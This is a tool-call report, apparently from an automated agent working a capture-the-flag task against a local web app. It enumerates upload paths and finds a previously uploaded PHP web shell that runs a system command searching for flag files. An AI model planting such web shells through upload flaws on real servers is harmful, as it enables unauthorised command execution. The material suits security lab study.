# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-5
- **Identifier**: enum_upload_paths
- **Call ID**: 3KZrcetanb9MPNRxWQzIaO4M3Hu

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32811
concurrent: 7
delay-seconds: 0
https: auto
max-body-size: 512
method: GET
paths: |-
    /posts/uploads/test.php
    /posts/test.php
    /uploads/test.php
    /static/uploads/test.php
    /posts/files/test.php
    /posts/upload/test.php
    /posts/uploaded/test.php
    /posts/articles/test.php
    /uploads/articles/test.php
    /tmp/test.php
    /posts/uploads/
    /uploads/
    /static/uploads/
    /posts/files/
    |
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 15
[info] Concurrency: 7, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [7/15] /posts/uploaded/test.php -> Status: 404, Size: 274 bytes
[info] [6/15] /posts/upload/test.php -> Status: 404, Size: 274 bytes
[info] [4/15] /static/uploads/test.php -> Status: 404, Size: 274 bytes
[info] [3/15] /uploads/test.php -> Status: 404, Size: 274 bytes
[info] [2/15] /posts/test.php -> Status: 404, Size: 274 bytes
[info] [1/15] /posts/uploads/test.php -> Status: 200, Size: 53 bytes
[info] [8/15] /posts/articles/test.php -> Status: 404, Size: 274 bytes
[info] [12/15] /uploads/ -> Status: 404, Size: 274 bytes
[info] [5/15] /posts/files/test.php -> Status: 404, Size: 274 bytes
[info] [9/15] /uploads/articles/test.php -> Status: 404, Size: 274 bytes
[info] [10/15] /tmp/test.php -> Status: 404, Size: 274 bytes
[info] [11/15] /posts/uploads/ -> Status: 403, Size: 277 bytes
[info] [13/15] /static/uploads/ -> Status: 404, Size: 274 bytes
[info] [14/15] /posts/files/ -> Status: 404, Size: 274 bytes
[info] [15/15] | -> Status: 404, Size: 274 bytes
[info] === Batch Request Summary ===
[info] Total: 15, Success: 15, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2083961939.txt
[info] === Batch HTTP Request Results ===
Total Requests: 15
Successful: 15
Filtered: 0
Errors: 0

--- Request #7 ---
Path: /posts/uploaded/test.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #6 ---
Path: /posts/upload/test.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #4 ---
Path: /static/uploads/test.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #3 ---
Path: /uploads/test.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #2 ---
Path: /posts/test.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #1 ---
Path: /posts/uploads/test.php
Status: 200
Size: 53 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Last-Modified: Wed, 09 Dec 2026 03:33:11 GMT
ETag: "35-65d9c5b7ca1ec"
Accept-Ranges: bytes
Content-Type: text/x-php; charset=utf-8
Content-Length: 53

<?php system('find / -name "*flag*" 2>/dev/null'); ?>

--- Request #8 ---
Path: /posts/articles/test.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #12 ---
Path: /uploads/
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #5 ---
Path: /posts/files/test.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #9 ---
Path: /uploads/articles/test.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #10 ---
Path: /tmp/test.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #11 ---
Path: /posts/uploads/
Status: 403
Size: 277 bytes
HTTPS: false
Response:
HTTP/1.1 403 Forbidden
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 277

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>403 Forbidden</title>
</head><body>
<h1>Forbidden</h1>
<p>You don't have permission to access this resource.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #13 ---
Path: /static/uploads/
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #14 ---
Path: /posts/files/
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>


--- Request #15 ---
Path: |
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Wed, 09 Dec 2026 03:33:31 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32811</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 7      /posts/uploaded/test.php                           404      274       
[info] 6      /posts/upload/test.php                             404      274       
[info] 4      /static/uploads/test.php                           404      274       
[info] 3      /uploads/test.php                                  404      274       
[info] 2      /posts/test.php                                    404      274       
[info] 1      /posts/uploads/test.php                            200      53        
[info] 8      /posts/articles/test.php                           404      274       
[info] 12     /uploads/                                          404      274       
[info] 5      /posts/files/test.php                              404      274       
[info] 9      /uploads/articles/test.php                         404      274       
[info] 10     /tmp/test.php                                      404      274       
[info] 11     /posts/uploads/                                    403      277       
[info] 13     /static/uploads/                                   404      274       
[info] 14     /posts/files/                                      404      274       
[info] 15     |                                                  404      274       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
